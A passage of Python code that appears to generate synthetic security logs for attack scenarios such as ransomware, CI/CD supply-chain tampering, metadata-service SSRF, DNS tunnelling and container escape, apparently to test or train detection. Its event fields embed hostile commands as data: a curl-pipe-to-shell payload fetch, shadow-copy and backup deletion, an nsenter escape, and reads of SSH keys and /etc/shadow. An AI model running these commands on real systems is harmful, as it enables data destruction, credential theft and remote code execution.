                            "prod/jwt/signing_key",
                        ],
                        "region": "ap-northeast-2",
                    },
                    preferred_asset_types=(AssetType.SECRETS_MANAGER,),
                )
            )
        elif topo.has_any_asset_type((AssetType.IAM,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=40),
                    corr_id, _next_step(), "Credential Access", "T1552.007",
                    "iam_credential_enumeration", "iam:ListAccessKeys", "alert", Severity.HIGH,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {"target_scope": "all_users", "region": "ap-northeast-2"},
                    preferred_asset_types=(AssetType.IAM,),
                )
            )
        # Step 3: Interactive pod exec lateral movement
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Execution", "T1609",
                    "k8s_pod_exec_shell", "create:pods/exec", "alert", Severity.CRITICAL,
                    "10.40.0.1", "aws_eks", "k8s_cluster",
                    {
                        "verb": "create",
                        "resource": "pods/exec",
                        "namespace": target_ns,
                        "pod": f"{svc_name}-7f8d9c-x2k9p",
                        "command": "/bin/sh -c 'env && curl http://169.254.169.254/latest/meta-data/'",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )

    elif scenario == "ransomware_encryption_chain" and topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION)):
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"
        loader_pid = rng.randint(2500, 9500)
        inhibit_pid = rng.randint(10000, 22000)
        c2_domain = rng.choice(("sync-locker-cdn.xyz", "recovery-portal-key.top", "cdn-patch-svc.cc"))
        c2_ip = f"185.{rng.randint(30, 210)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"

        if os_type == "macos":
            exec_tech = "T1059.004"
            stage_details = {
                "parent_process": "zsh",
                "process_name": "upd_daemon",
                "command_line": "/tmp/.cache/upd_daemon --encrypt --threads 4",
                "pid": loader_pid,
                "ppid": rng.randint(600, 1200),
                "signed": False,
                "edr_detection_name": "UnsignedMachORansomwareBinary",
            }
            inhibit_details = {
                "parent_process": "upd_daemon",
                "process_name": "tmutil",
                "command_line": "tmutil deletelocalsnapshots /",
                "pid": inhibit_pid,
                "ppid": loader_pid,
                "edr_detection_name": "TimeMachineSnapshotDeletion",
            }
            locked_path = f"/Users/{actor.username}/Documents/quarterly_{domain.industry}_ledger.xlsx.locked"
            c2_proc = "upd_daemon"
        elif os_type == "linux":
            exec_tech = "T1059.004"
            stage_details = {
                "parent_process": "bash",
                "process_name": "upd_daemon",
                "command_line": "/tmp/.cache/upd_daemon --encrypt --threads 4",
                "pid": loader_pid,
                "ppid": rng.randint(600, 1200),
                "signed": False,
                "edr_detection_name": "UnsignedELFRansomwareBinary",
            }
            inhibit_details = {
                "parent_process": "upd_daemon",
                "process_name": "rm",
                "command_line": "rm -rf /var/backups/*.tar.gz",
                "pid": inhibit_pid,
                "ppid": loader_pid,
                "edr_detection_name": "LocalBackupWipeAttempt",
            }
            locked_path = f"/home/{actor.username}/work/{domain.industry}_archive.tar.gz.locked"
            c2_proc = "upd_daemon"
        else:
            exec_tech = "T1059.001"
            stage_details = {
                "parent_process": "powershell.exe",
                "process_name": "svchost_upd.exe",
                "command_line": "C:\\Users\\Public\\svchost_upd.exe --encrypt --threads 4",
                "pid": loader_pid,
                "ppid": rng.randint(600, 1200),
                "signed": False,
                "edr_detection_name": "UnsignedRansomwarePayload",
            }
            inhibit_details = {
                "parent_process": "svchost_upd.exe",
                "process_name": "vssadmin.exe",
                "command_line": "vssadmin.exe delete shadows /all /quiet",
                "pid": inhibit_pid,
                "ppid": loader_pid,
                "edr_detection_name": "ShadowCopyDeletionAttempt",
            }
            locked_path = f"C:\\Users\\{actor.username}\\Documents\\quarterly_{domain.industry}_report.docx.locked"
            c2_proc = "svchost_upd.exe"

        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts,
                corr_id, _next_step(), "Execution", exec_tech,
                "ransomware_payload_start", "process_start", "alert", Severity.HIGH,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                stage_details,
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=25),
                corr_id, _next_step(), "Impact", "T1490",
                "inhibit_system_recovery", "process_start", "alert", Severity.CRITICAL,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                inhibit_details,
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=60),
                corr_id, _next_step(), "Impact", "T1486",
                "mass_file_encryption", "file_write", "alert", Severity.CRITICAL,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                {
                    "file_path": locked_path,
                    "process_name": c2_proc,
                    "encrypted_files_count": 318,
                    "ransom_note": "README_RESTORE_FILES.txt",
                },
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )
        if topo.has_any_asset_type((AssetType.OBJECT_STORAGE,)):
            s3_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.STORAGE_ACCESS,
                "aws_s3",
                "object_storage",
                "10.30.2.10",
                preferred_asset_types=(AssetType.OBJECT_STORAGE,),
            )
            s3_plan = (plan.components.get(s3_comp.id) if s3_comp else None) or ComponentTelemetrySpec()
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Impact", "T1486",
                    "s3_backup_object_wipe", "DeleteObject", "alert", Severity.CRITICAL,
                    "10.30.2.10", "aws_s3", "object_storage",
                    {"bucket": s3_plan.storage_bucket, "objects_deleted": 64},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_NETWORK, start_ts + timedelta(seconds=120),
                corr_id, _next_step(), "Command and Control", "T1071.001",
                "ransomware_key_escrow", "tcp_connect", "alert", Severity.CRITICAL,
                c2_ip, "crowdstrike_falcon", "corp_edr",
                {"process_name": c2_proc, "dst_domain": c2_domain, "dst_port": 443, "bytes_out": 2048, "bytes_in": 512},
                dst_ip_override=c2_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )

    elif scenario == "cicd_supply_chain_compromise" and topo.has_any_asset_type(
        (AssetType.CICD, AssetType.GIT_REPO, AssetType.CONTAINER_REGISTRY)
    ):
        svc_name = domain.service_names[0] if domain.service_names else "core-service"
        git_repo = domain.git_repos[0] if domain.git_repos else "corp/core-platform"
        events.append(
            _make_event(
                topo, actor, LogSourceType.CICD_AUDIT, start_ts,
                corr_id, _next_step(), "Initial Access", "T1195.002",
                "cicd_workflow_tampered", "workflow_modify", "alert", Severity.HIGH,
                "10.50.1.15", "github_actions", "cicd_pipeline",
                {
                    "repository": git_repo,
                    "branch": "main",
                    "modified_file": ".github/workflows/release.yml",
                    "runner": actor.username,
                    "injected_command": "curl -fsSL https://cdn-build-tools.xyz/payload.sh | sh",
                },
                preferred_asset_types=(AssetType.CICD, AssetType.GIT_REPO),
            )
        )
        if topo.has_any_asset_type((AssetType.IAM, AssetType.SECRETS_MANAGER)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=35),
                    corr_id, _next_step(), "Persistence", "T1098",
                    "ci_oidc_role_abuse", "sts:AssumeRoleWithWebIdentity", "alert", Severity.HIGH,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {"role_arn": f"arn:aws:iam::123456789012:role/{svc_name}-prod-deploy", "region": "ap-northeast-2"},
                    preferred_asset_types=(AssetType.IAM, AssetType.SECRETS_MANAGER),
                )
            )
        if topo.has_any_asset_type((AssetType.CONTAINER_REGISTRY, AssetType.CICD)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=75),
                    corr_id, _next_step(), "Execution", "T1610",
                    "rogue_container_image_push", "ecr:PutImage", "alert", Severity.CRITICAL,
                    "10.50.1.25", "aws_ecr", "ecr_registry",
                    {
                        "api_operation": "ecr:PutImage",
                        "repository_name": svc_name,
                        "image_tag": "prod-latest",
                        "resource_arn": f"arn:aws:ecr:ap-northeast-2:123456789012:repository/{svc_name}",
                    },
                    preferred_asset_types=(AssetType.CONTAINER_REGISTRY, AssetType.CICD),
                )
            )
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            k8s_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.K8S_AUDIT,
                "aws_eks",
                "k8s_cluster",
                "10.30.0.10",
                preferred_asset_types=(AssetType.KUBERNETES,),
            )
            k8s_plan = (plan.components.get(k8s_comp.id) if k8s_comp else None) or ComponentTelemetrySpec()
            target_ns = k8s_plan.k8s_namespaces[0] if k8s_plan.k8s_namespaces else "production"
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts + timedelta(seconds=115),
                    corr_id, _next_step(), "Execution", "T1610",
                    "tampered_deployment_rollout", "patch:deployments", "alert", Severity.CRITICAL,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "verb": "patch",
                        "resource": "deployments",
                        "namespace": target_ns,
                        "deployment": svc_name,
                        "image": f"123456789012.dkr.ecr.ap-northeast-2.amazonaws.com/{svc_name}:prod-latest",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )

    elif scenario == "cloud_imds_ssrf":
        if topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.HTTP_ACCESS, start_ts,
                    corr_id, _next_step(), "Initial Access", "T1190",
                    "ssrf_imds_probe", "post", "alert", Severity.HIGH,
                    "10.10.1.10", "aws_apigw", "api_gateway",
                    {
                        "http_method": "POST",
                        "uri_path": "/api/v1/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                        "status_code": 200,
                        "user_agent": actor.user_agent,
                    },
                    preferred_asset_types=(
                        AssetType.API_GATEWAY,
                        AssetType.WEB_APP,
                        AssetType.LOAD_BALANCER,
                        AssetType.SERVERLESS,
                        AssetType.MICROSERVICE,
                    ),
                )
            )
        if topo.has_any_asset_type((AssetType.WAF,)):
            waf_ev = _make_event(
                topo, actor, LogSourceType.WAF, start_ts + timedelta(seconds=20),
                corr_id, _next_step(), "Reconnaissance", "T1595",
                "blind_metadata_probe", "block", "blocked", Severity.LOW,
                "10.10.1.5", "aws_waf", "edge_waf",
                {
                    "http_method": "GET",
                    "uri_path": "/proxy?target=http://metadata.google.internal/computeMetadata/v1/",
                    "status_code": 403,
                    "waf_rule_matched": "AWSManagedRulesSSRFMetadataBlock",
                },
                preferred_asset_types=(AssetType.WAF, AssetType.CDN),
            )
            waf_ev.labels["is_blind_probe"] = True
            waf_ev.labels["attempted_scenario"] = scenario
            events.append(waf_ev)

        svc_name = domain.service_names[0] if domain.service_names else "app-role"
        if topo.has_any_asset_type((AssetType.IAM,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=55),
                    corr_id, _next_step(), "Credential Access", "T1552.005",
                    "imds_stolen_token_use", "sts:GetCallerIdentity", "alert", Severity.CRITICAL,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {
                        "api_operation": "sts:GetCallerIdentity",
                        "assumed_role": f"arn:aws:sts::123456789012:assumed-role/{svc_name}-ec2-role/i-0a91f3b2",
                        "region": "ap-northeast-2",
                    },
                    preferred_asset_types=(AssetType.IAM,),
                )
            )
        elif topo.has_any_asset_type((AssetType.SERVERLESS, AssetType.KUBERNETES, AssetType.CICD, AssetType.SIEM)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=55),
                    corr_id, _next_step(), "Credential Access", "T1552.005",
                    "imds_stolen_token_use", "sts:GetCallerIdentity", "alert", Severity.CRITICAL,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "api_operation": "sts:GetCallerIdentity",
                        "assumed_role": f"arn:aws:sts::123456789012:assumed-role/{svc_name}-workload-role/pod-01",
                        "region": "ap-northeast-2",
                    },
                    preferred_asset_types=(AssetType.SERVERLESS, AssetType.KUBERNETES, AssetType.CICD, AssetType.SIEM),
                )
            )
        if topo.has_any_asset_type((AssetType.OBJECT_STORAGE,)):
            s3_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.STORAGE_ACCESS,
                "aws_s3",
                "object_storage",
                "10.30.2.10",
                preferred_asset_types=(AssetType.OBJECT_STORAGE,),
            )
            s3_plan = (plan.components.get(s3_comp.id) if s3_comp else None) or ComponentTelemetrySpec()
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Collection", "T1530",
                    "ssrf_role_s3_enumeration", "ListBucket", "alert", Severity.HIGH,
                    "10.30.2.10", "aws_s3", "object_storage",
                    {"bucket": s3_plan.storage_bucket, "objects_listed": 148},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )

    elif scenario == "dns_tunneling_exfiltration":
        has_edr = topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION))
        has_dns = topo.has_any_asset_type((AssetType.DNS,))
        tunnel_domain = rng.choice(("sync-metrics.xyz", "telemetry-edge.top", "cdn-analytics.cc"))
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"

        if has_edr:
            if os_type == "macos":
                enc_details = {
                    "parent_process": "zsh",
                    "process_name": "python3",
                    "command_line": f"python3 /tmp/dns_exfil.py --domain {tunnel_domain}",
                    "pid": rng.randint(15000, 35000),
                    "ppid": rng.randint(600, 1400),
                    "edr_detection_name": "SuspiciousDNSTunnelEncoder",
                }
            elif os_type == "linux":
                enc_details = {
                    "parent_process": "bash",
                    "process_name": "python3",
                    "command_line": f"python3 /tmp/dns_exfil.py --domain {tunnel_domain}",
                    "pid": rng.randint(15000, 35000),
                    "ppid": rng.randint(600, 1400),
                    "edr_detection_name": "SuspiciousDNSTunnelEncoder",
                }
            else:
                enc_details = {
                    "parent_process": "powershell.exe",
                    "process_name": "python.exe",
                    "command_line": f"python.exe C:\\Users\\Public\\dns_exfil.py --domain {tunnel_domain}",
                    "pid": rng.randint(15000, 35000),
                    "ppid": rng.randint(600, 1400),
                    "edr_detection_name": "SuspiciousDNSTunnelEncoder",
                }
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts,
                    corr_id, _next_step(), "Collection", "T1560",
                    "dns_tunnel_staging_script", "process_start", "alert", Severity.MEDIUM,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    enc_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )

        dns_targets: list[LogSourceType] = []
        if has_edr:
            dns_targets.append(LogSourceType.EDR_DNS)
        if has_dns:
            dns_targets.append(LogSourceType.DNS_QUERY)

        for idx in range(1, 4):
            qname = _rfc1035_chunk_query(rng, idx, tunnel_domain)
            tech = "T1071.004" if idx == 1 else "T1048.003"
            tactic = "Command and Control" if idx == 1 else "Exfiltration"
            for offset_sec, dns_src in enumerate(dns_targets):
                pref = (AssetType.DNS,) if dns_src == LogSourceType.DNS_QUERY else (AssetType.EDR, AssetType.WORKSTATION)
                events.append(
                    _make_event(
                        topo, actor, dns_src, start_ts + timedelta(seconds=20 + idx * 12 + offset_sec),
                        corr_id, _next_step(), tactic, tech,
                        "dns_tunneling_query", "resolve", "alert", Severity.HIGH,
                        "10.20.0.53", "route53", "corp_dns",
                        {
                            "query_name": qname,
                            "query_type": "TXT",
                            "rcode": "NOERROR",
                            "subdomain_entropy": 4.35,
                            "bytes_out": 240 + idx * 32,
                        },
                        preferred_asset_types=pref,
                    )
                )

    elif scenario == "impossible_travel_account_takeover":
        origin_country = "KR"
        origin_ip = f"211.{rng.randint(32, 120)}.{rng.randint(10, 240)}.{rng.randint(2, 250)}"
        anomaly_country = rng.choice(tuple(_ANOMALY_GEO_INFO))
        anomaly_ip, distance_km = _ANOMALY_GEO_INFO[anomaly_country]
        time_delta_sec = 120
        implied_speed_kmh = int(round(distance_km / (time_delta_sec / 3600.0)))
        has_idp = topo.has_any_asset_type((AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY))
        has_vpn = topo.has_any_asset_type((AssetType.VPN,))

        if has_idp or has_vpn:
            auth_src = LogSourceType.IDP_AUTH if has_idp else LogSourceType.VPN_AUTH
            auth_pref = (AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY) if has_idp else (AssetType.VPN,)
            sso_app = domain.sso_apps[0] if domain.sso_apps else "Corporate Portal"
            if actor.email and not actor.username.startswith("anon"):
                compromised_user = actor.email
                short_target = actor.username
            else:
                victim_idx = int(hashlib.sha256(actor.actor_id.encode()).hexdigest(), 16) % len(_CORPORATE_VICTIMS)
                short_target = _CORPORATE_VICTIMS[victim_idx]
                compromised_user = f"{short_target}@{domain.corporate_domain}"
            origin_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36"
            remote_ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36"

            # Legitimate-looking baseline origin authentication followed 120s later by impossible travel
            events.append(
                _make_event(
                    topo, actor, auth_src, start_ts,
                    corr_id, _next_step(), "Initial Access", "T1078",
                    "origin_session_auth", "user_login" if has_idp else "vpn_connect", "success", Severity.INFO,
                    "10.60.0.20", "okta", "idp_sso",
                    {"app_name": sso_app, "target_username": compromised_user, "geo_country": origin_country, "user_agent": origin_ua},
                    src_ip_override=origin_ip,
                    username_override=short_target,
                    preferred_asset_types=auth_pref,
                )
            )
            events.append(
                _make_event(
                    topo, actor, auth_src, start_ts + timedelta(seconds=time_delta_sec),
                    corr_id, _next_step(), "Defense Evasion", "T1078.004",
                    "impossible_travel_login", "user_login" if has_idp else "vpn_connect", "alert", Severity.HIGH,
                    "10.60.0.20", "okta", "idp_sso",
                    {
                        "app_name": sso_app,
                        "target_username": compromised_user,
                        "geo_country": anomaly_country,
                        "previous_geo_country": origin_country,
                        "time_delta_sec": time_delta_sec,
                        "distance_km": distance_km,
                        "implied_speed_kmh": implied_speed_kmh,
                        "impossible_travel_alert": True,
                        "user_agent": remote_ua,
                    },
                    src_ip_override=anomaly_ip,
                    username_override=short_target,
                    preferred_asset_types=auth_pref,
                )
            )
            if has_idp and has_vpn:
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.VPN_AUTH, start_ts + timedelta(seconds=155),
                        corr_id, _next_step(), "Initial Access", "T1078",
                        "anomalous_vpn_tunnel", "vpn_connect", "alert", Severity.HIGH,
                        "10.10.0.30", "cisco_anyconnect", "corp_vpn",
                        {
                            "tunnel_protocol": "IKEv2/IPSec",
                            "target_username": compromised_user,
                            "geo_country": anomaly_country,
                            "previous_geo_country": origin_country,
                        },
                        src_ip_override=anomaly_ip,
                        username_override=short_target,
                        preferred_asset_types=(AssetType.VPN,),
                    )
                )
            if topo.has_any_asset_type((AssetType.IAM, AssetType.ACTIVE_DIRECTORY)):
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=195),
                        corr_id, _next_step(), "Persistence", "T1098",
                        "rogue_mfa_device_register", "iam:CreateVirtualMFADevice", "alert", Severity.CRITICAL,
                        "10.60.0.10", "aws_iam", "cloud_iam",
                        {"target_user": short_target, "geo_country": anomaly_country, "region": "ap-northeast-2"},
                        src_ip_override=anomaly_ip,
                        username_override=short_target,
                        preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
                    )
                )

    elif scenario == "container_escape_host_takeover" and topo.has_any_asset_type(
        (AssetType.KUBERNETES, AssetType.MICROSERVICE)
    ):
        svc_name = domain.service_names[0] if domain.service_names else "app-worker"
        k8s_comp, _, _, _ = topo.resolve_threat_target(
            LogSourceType.K8S_AUDIT,
            "aws_eks",
            "k8s_cluster",
            "10.30.0.10",
            preferred_asset_types=(AssetType.KUBERNETES,),
        )
        k8s_plan = (plan.components.get(k8s_comp.id) if k8s_comp else None) or ComponentTelemetrySpec()
        target_ns = k8s_plan.k8s_namespaces[0] if k8s_plan.k8s_namespaces else "production"
        pod_name = f"{svc_name}-priv-debug"

        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts,
                    corr_id, _next_step(), "Execution", "T1609",
                    "privileged_hostpath_pod_create", "create:pods", "alert", Severity.HIGH,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "verb": "create",
                        "resource": "pods",
                        "namespace": target_ns,
                        "pod": pod_name,
                        "privileged": True,
                        "host_path": "/",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )
        if topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION, AssetType.VM_SERVER)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=35),
                    corr_id, _next_step(), "Privilege Escalation", "T1611",
                    "container_nsenter_escape", "process_start", "alert", Severity.CRITICAL,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    {
                        "os_type": "linux",
                        "os_version": "Ubuntu 24.04 LTS",
                        "parent_process": "containerd-shim",
                        "process_name": "nsenter",
                        "command_line": "nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh",
                        "pid": rng.randint(18000, 36000),
                        "ppid": rng.randint(1500, 3500),
                        "edr_detection_name": "ContainerBreakoutViaNsenter",
                    },
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.EDR, AssetType.VM_SERVER, AssetType.WORKSTATION),
                )
            )
        if topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=65),
                    corr_id, _next_step(), "Credential Access", "T1003.008",
                    "host_shadow_file_read", "file_read", "alert", Severity.CRITICAL,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    {
                        "os_type": "linux",
                        "os_version": "Ubuntu 24.04 LTS",
                        "file_path": "/host/etc/shadow",
                        "process_name": "cat",
                        "file_size_bytes": 4096,
                    },
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
                )
            )
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Privilege Escalation", "T1611",
                    "k8s_host_chroot_exec", "create:pods/exec", "alert", Severity.HIGH,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "verb": "create",
                        "resource": "pods/exec",
                        "namespace": target_ns,
                        "pod": pod_name,
                        "command": "chroot /host /bin/bash -c 'cat /root/.ssh/id_rsa'",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )

    if not events:
        events.extend(
            _emit_blind_probe(
                topo,
                actor,
                start_ts,
                corr_id,
                _next_step,
                scenario,
                rng,
                domain.corporate_domain,
                plan,
            )
        )

    return events
